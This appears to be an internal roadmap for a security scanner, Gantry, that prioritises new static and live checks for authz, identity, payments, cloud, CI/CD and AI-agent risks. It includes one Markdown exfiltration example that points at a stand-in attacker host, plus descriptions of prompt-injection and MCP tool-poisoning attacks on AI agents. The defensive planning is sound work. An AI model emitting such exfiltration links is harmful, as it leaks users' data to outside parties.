# Gantry security roadmap: from baseline to full-spectrum

_Forward-looking plan, 2026-12-11, folding in the catalog review of the 180-check set ([Gantry Check Catalog](https://claude.ai/artifact/2e1GGkeGvWDzC6isHPszEU)). Gantry is strong on startup/modern-web baseline security (RLS, IDOR, basic LLM/RAG leakage, Stripe/Supabase misconfigs, FinOps, compliance) but not yet full-spectrum. This doc is the prioritized path to close the gap. Live-check tiers and the current built set live in [LIVE_CHECK_CATALOG.md](LIVE_CHECK_CATALOG.md); static rules in [RULES_SPEC.md](RULES_SPEC.md). Proposed IDs are suggestions; confirm the next free ID per series at build time._

Severity uses the catalog's scale. "Static" = a rule over the code (Gantry's strength: points at the line). "Live" = a `canary`/`attack` probe against a running target. Many gaps have both; the static half usually ships first because it needs no fixture.

## Status: already shipped (2026-12-11)

- **CAN-06, CAN-23 → `unverified` outcome.** Passive, unauthenticated runs no longer claim a clean pass for signed-in behaviour; a new `unverified` bucket on `CanaryReport` renders `? CAN-xx unverified`, reason in `notices`. Real findings unchanged.
- **PT-02 mutation gate.** Still runs on loopback; against a non-local target it SKIPs unless `--allow-mutations` is set, so confirming an unauth write never changes data on a real site without the gate.

## Priority phases (the build order)

### Phase 0 — fix false-confidence and safety bugs first

The scanner must not lie about what it verified, or mutate a real target by default. Three more checks share the exact structural bugs we just fixed on CAN-06/CAN-23/PT-02:

| ID | Fix | Kind |
|---|---|---|
| **CAN-07** | Cookieless GETs rarely trigger a login `Set-Cookie`, so a pass is a silent false pass. Emit **`unverified`** unless an auth/session `Set-Cookie` is observed; a real pass needs an auth fixture. (Same pattern as CAN-06/23 — reuse the `unverified` bucket.) | canary |
| **PT-04** | Forged Stripe/Clerk/Svix webhook: if the endpoint is vulnerable the forged event **mutates DB state / grants entitlements**. Move behind `--allow-mutations` (loopback-exempt, like PT-02), or require a sandbox/dry-run target. | attack |
| **PT-05** | Live LLM prompt-injection / rate-limit probing **incurs paid API spend and can fire agentic tool calls**. Gate active LLM probes behind a cost/mutation flag, or strictly bound request count and block tool execution. | attack |
| **PT-23** | Leaked-key liveness (deferred). Without it SEC-06 secret-scanning is noisy and never confirms blast radius. Ship as opt-in, per-run-consent vendor read-only identity calls. | attack |
| **PT-14b** | Reset-token reuse / expiry / sign-in-before-verify (deferred). Needs a mail-catcher fixture. | attack |

**→ The CAN-07, PT-04 and PT-05 gate fixes are small and go in the midnight batch alongside Phase 2's Batch 1 (below).**

### Phase 1 — the two foundational scanner upgrades

These unblock whole classes of checks, so they come before the authz rules that depend on them.

1. **Multi-persona authenticated test harness.** Live probes support at most one `--session-cookie` today, so same-tenant horizontal/vertical authz, BOPLA field leaks and post-revocation access can't be verified dynamically. Build a fixture of **≥4 roles across 2 tenants**: Org A Admin, Org A Member, Org A Revoked, Org B Member. This is the prerequisite for the live half of most Phase 2 authz checks.
2. **Attack-surface / route-inventory diff ("deployed but unassessed").** `attack` only probes routes the static scan parsed; CAN-21/24 only guess common subdomains/paths. Add a read-only comparison of the **gateway / OpenAPI / deployed-route inventory** against the scanned revision and report unmatched routes (shadow/zombie routes, legacy API versions, CDN rewrites, drifted schemas) as **deployed but unassessed**.

### Phase 2 — high-impact authz, identity and payment gaps

**Batch 1 (authz) — the midnight batch, static:**
- **BOPLA / over-fetch** — ✅ **shipped as SEC-23** (HIGH). Prisma `findMany` of a table with a PII/authz/credential column, returned with no `select`/`omit` or DTO. `findUnique`, explicit projections and `.map`-to-DTO stay silent. Covers Prisma `findMany` and Supabase `.select("*")`; Drizzle/Mongoose collection reads are the follow-up.
- **Current-permission RAG** (extend VEC-01 / LGL-01) — **held for a design call, not shipped tonight.** The honest static signal is narrow: "retrieval scoped only by a per-tenant namespace/collection fixed at index time, with no query-time ACL/tenant/matter filter," so a user whose access was revoked after indexing still retrieves. The risk is a false-positive in the other direction: a per-tenant namespace is a *recommended* pattern (Pinecone's own guidance) and is fine for apps without per-document revocation, so flagging every namespace-scoped RAG at HIGH would be noise — exactly the false-confidence Phase 0 exists to avoid. Open questions before building: (a) advisory NOTICE vs. a blocking finding; (b) gate behind a `rag-acl` profile so it only fires where the app declares per-doc revocation; (c) whether the clean-saas pattern (query-time `org_id` filter) should count as sufficient. Needs a vulnerable fixture that scopes by namespace only, added without perturbing VEC-01/VEC-02.

**Batch 2+ (identity & payments):**
- **Same-tenant RBAC/ABAC** — horizontal/vertical authz within a tenant (needs the Phase-1 harness for the live half).
- **MFA & account recovery** — MFA enforcement on privileged accounts, downgrade/weaker-alternate sign-in paths, session-only factor swaps, recovery-code reuse. Where an external IdP enforces MFA, use its policy as evidence.
- **JWT claim & purpose validation** — ✅ **shipped as SEC-24** (HIGH, static): `jwt.verify`/`jwtVerify` with no `audience`/`issuer`. Still to add: `azp`/`typ` ID-token-as-access-token and `jku`/`x5u`/`kid` header abuse (extend PT-25 live).
- **Password storage** — ✅ **shipped as SEC-25** (HIGH, static): fast general-purpose hash (MD5/SHA-1/SHA-2) of a password input. Still to add: plaintext storage (ORM write of a `password` column from raw input) and weak work factors.
- **Constant-time comparison** — ✅ **shipped as SEC-26** (HIGH, static): `===`/`!==` on a secret/token/signature/HMAC/API-key, vs. `timingSafeEqual`/`compare_digest`.
- **Payment & fulfillment integrity** (new, PAY/SEC) — ✅ **client-amount shipped as PAY-04** (HIGH): `unit_amount`/`amount`/`price`/`quantity` set from request input in a payment-SDK call; a server-side price lookup from a validated plan id stays silent. Still to build: (2) *fulfillment without reconciliation* — `amount`/`unit_amount`/`price` in a Stripe/checkout call tainted from `req.body`/`searchParams` (reuse SEC-10's taint helpers); needs a new checkout route in the fixture, which also trips SEC-13/SEC-14 and so needs their EXPECT updated in the same change. (2) *fulfillment without reconciliation* — a webhook handler that grants credits/plan/access without reading the event's `amount`/`currency`/order id; both the vulnerable and clean fixtures currently skip this reconciliation, so the clean webhook must first be hardened (verify amount/currency against the order) before the rule can be silent on it. Also: negative quantities/amounts.

### Phase 3 — cloud, CI/CD, fail-open and agentic coverage

**Identity & session lifecycle (OWASP A07:2025):**
- **Session fixation** (ID rotation on login/privilege elevation) and **global session invalidation** on password reset / email change / role downgrade / suspension (esp. long-lived JWTs & refresh tokens).
- **Step-up re-authentication** on sensitive mutations (change email/payout bank details, generate API keys, bulk export, delete org).
- **OAuth/OIDC/SAML edge cases**: pre-account-takeover (auto-merging unverified email/password accounts with OAuth logins), refresh-token rotation/reuse detection, **SAML XML signature wrapping (XSW)** / assertion replay. (PT-34 already covers redirect_uri/state/PKCE.)
- **Browser token storage & API-key hygiene**: ✅ **web-storage tokens shipped as CLIENT-05** (bearer/JWT/API key in localStorage/sessionStorage). Still to add: tokens leaked in URL query/Referer, user-generated API keys stored in plaintext without hashing/expiry.

**Crypto, integrity & fail-open (A04/A08/A10:2025):**
- **Weak crypto / PRNG**: ✅ **shipped** — SEC-27 (non-crypto PRNG for a token/OTP/secret/reset code, context-gated so jitter stays silent) and SEC-28 (ECB mode / static IV). Still to add: hardcoded symmetric keys.
- **Fail-open security controls**: ✅ **shipped as SEC-29** — a `try`/`catch` (or Python `except`) around an authz/verify decision whose catch returns allow (`true`/`next()`/2xx), gated to authz-context functions. Still to add: rate-limiter default-allow on a Redis timeout.
- **SRI & artifact provenance**: verify SRI hashes on external scripts/styles; build-artifact signing/attestation. (CAN-19 flags compromised/unpinned scripts but not missing SRI.)

**Web / API / business-logic (A01/A05/A06:2025):**
- **Stored XSS, DOM XSS, postMessage**: ✅ **postMessage shipped as CLIENT-03** (message handler reading `event.data` with no `event.origin` check). ✅ DOM XSS also shipped as CLIENT-04 (URL data into innerHTML/document.write/eval). Browser token storage shipped as CLIENT-05 (token in localStorage/sessionStorage). Still to add: stored XSS.
- **Host-header poisoning, request smuggling, web cache deception**: ✅ **reset-URL hijacking shipped as SEC-30** (a security link built from the Host / X-Forwarded-Host header). Still to add: unkeyed-header cache poisoning, HTTP/1.1–H2 smuggling.
- **CSWSH**: Origin validation on cookie-authenticated WebSocket handshakes (pairs with the per-message WS authz rule).
- **Races & multi-step bypass**: single-use coupon/referral/seat-limit TOCTOU, workflow step-skipping. (PAY-02 is balance-only.)
- **Parsing / export / upload**: ✅ **XXE shipped as SEC-32** and **CSV/Excel formula injection as SEC-31**. Still to add: decompression bombs (zip/gzip/image pixel floods — FIN-04 is raw size only); GraphQL depth/complexity DoS (PT-36 is alias/batch only); headless-browser / PDF-generator SSRF (Puppeteer/Playwright/wkhtmltopdf); presigned-URL abuse (size/MIME/TTL); user uploads served from the same origin without `Content-Disposition: attachment`.

**Agentic AI & MCP (OWASP LLM & Agentic Top 10:2026):**
- **MCP confused-deputy**: a tool using a shared privileged credential without enforcing the caller's permissions.
- **WebSocket / SSE / subscription authz**: per-message/per-subscription authorization, not just connection auth.
- **Destructive-tool guardrails / HITL (ASI02/LLM03)**: irreversible/external-side-effect tools (delete, email, refund, arbitrary webhook) must enforce human-in-the-loop or strict argument allowlists.
- **MCP tool poisoning / shadowing (ASI04)**: hidden prompt injection in tool descriptions/schemas, runtime schema drift ("rug pulls"), conflicting tool names across servers.
- **Markdown / indirect exfiltration (ASI01)**: chat UIs auto-rendering external Markdown images/links (`![leak](https://attacker.tld?d=...)`).
- **Agent memory poisoning (ASI06)**: cross-session memory stores without tenant/user isolation, provenance or injection sanitisation.
- **Sandbox hardening & inter-agent auth (ASI05/ASI07)**: code-exec tools blocking outbound egress / isolating filesystems; authenticated, integrity-checked multi-agent handoffs. (PY-03 is host-exec-sink only.)

**Cloud, supply chain, container (A02/A03:2025):**
- **Cloud IAM**: ✅ **shipped as IAC-03** — wildcard `Action "*"`/`Resource "*"` admin policies and wildcard-principal (`"*"`/`"AWS": "*"`) trust policies in Terraform. Still to add: cross-account trust missing `aws:SourceAccount`/`ExternalId` conditions, CDK/Pulumi coverage.
- **Granular CI/CD** (split CI-05): `pull_request_target` checkout exploits, unpinned third-party Actions (mutable tags vs commit SHAs), broad `GITHUB_TOKEN` permissions, `${{ github.event.* }}` script injection, wildcard OIDC `sub` trust.
- **Dependency confusion**: unscoped private package names vulnerable to public-registry takeover (npm/PyPI). (LEG-01 is slopsquatting; DEP-01–03 are CVE/age/lockfile.)
- **Container / K8s / network**: IMDSv2 enforcement, unpinned `:latest` images, container CVE scanning, privileged pods / dangerous Linux capabilities, missing NetworkPolicy, `0.0.0.0/0` on SSH/RDP/admin ports, unrestricted egress.

**Security logging & tamper resistance (A09:2025):**
- Always-on **security-event logging** (failed logins, MFA/password changes, role grants, 401/403 spikes), **log injection/forging** (unsanitised CRLF/JSON into logs), **append-only / tamper-evident audit storage**. (OPS-05 is Medium-only; HIPAA-02 is profile-gated.)

## Architectural / platform gaps (longer horizon)

- **Stack skew**: static rules target JS/TS, Python, Go/Rust, BaaS; thin on enterprise backends (Java/Spring, .NET, Rails, Laravel) and native mobile (iOS/Android MASVS: deep links, exported components, WebView bridges, ATS/cleartext, cert pinning).
- **Deferred live checks**: Sprint 24 browser/fault-proxy set (PT-12 pre-consent trackers, PT-15–17 model resilience + indirect injection, PT-19–22 mobile/a11y/DB-outage/load) still gate the client-side and fail-open verification above.

## Notes

- The published artifact catalog and its totals need refreshing once Phase 0/Batch-1 rules land.
- Precision first: every new rule needs a vulnerable **and** a clean fixture, and must leave the clean-* fixtures at 0 findings (the project's standing bar).
